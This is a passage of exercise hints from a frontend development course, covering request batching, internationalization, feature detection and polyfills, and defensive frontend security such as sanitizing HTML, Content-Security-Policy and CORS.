1. **Hint:** log inside the batch function and render 50 `load()` calls in one synchronous loop: one log line with up to 50 IDs. Duplicate IDs return the same promise, so `users.load('u1') === users.load('u1')` is `true`.
2. **Hint:** shuffle the server's response and drop one item. Because the batch function maps results back by ID and returns an `Error` for the missing one, only that `load()` rejects.
3. **Hint:** in the waterfall, requests whose start time equals another request's end time are probably dependent. Draw arrows only for real data dependencies (request B needs a value from response A); everything without an arrow can start immediately.

### S40. Internationalization and localization

1. **Hint:** create the formatters once per locale (for example in a module keyed by locale). In `ar-EG`, numbers use Arabic-Indic digits by default; that's correct, not a bug.
2. **Hint:** `new Intl.PluralRules('pl').select(n)` returns `'one'` for 1, `'few'` for 2–4 (and 22–24…), `'many'` for 5–21 and most others. Check the Network panel: switching to Polish loads only the `pl` chunk.
3. **Hint:** search the CSS for `left`, `right`, `margin-left`, `padding-right`, `text-align: left` and `border-left`, and replace each with its logical equivalent (`inline-start`, `inline-end`, `start`). Icons that indicate direction (arrows, chevrons) must be mirrored separately.

### S41. Feature detection, polyfills and progressive enhancement

1. **Hint:** add a DevTools **snippet** or a `<script>` before your app that deletes the API (`delete window.IntersectionObserver`), reload, and check that the fallback path works (for example, everything loads eagerly).
2. **Hint:** with JavaScript disabled, submitting the form should load `/search?q=…` from the server. With JavaScript enabled, `preventDefault()` takes over and the URL still updates via `pushState`, so both paths produce the same, shareable URL.
3. **Hint:** load the app in a current browser and in an old one (or emulate by forcing the polyfill branch) and compare the transferred JavaScript in the Network panel; the modern browser should download no polyfill chunks.

### S42. Frontend security essentials

1. **Hint:** with `innerHTML`, the payload's `onerror` runs; with `textContent`, the payload shows as literal text; with the capstone's `escapeHTML`, it shows as text inside your markup; with `DOMPurify.sanitize`, safe formatting like `<b>` survives but `onerror` is stripped.
2. **Hint:** start with `Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; require-trusted-types-for 'script'` and read the console reports. Typical fixes: move inline scripts to files (or add nonces), remove inline `style` attributes or allow `style-src` hashes, and route HTML insertion through one Trusted Types policy.
3. **Hint:** your explanation should include: the browser enforces the same-origin policy on *reading responses*; the server opts in with `Access-Control-Allow-Origin`; nothing in your frontend code can grant itself permission (that would defeat the purpose); a development proxy works because the request then comes from your own origin.

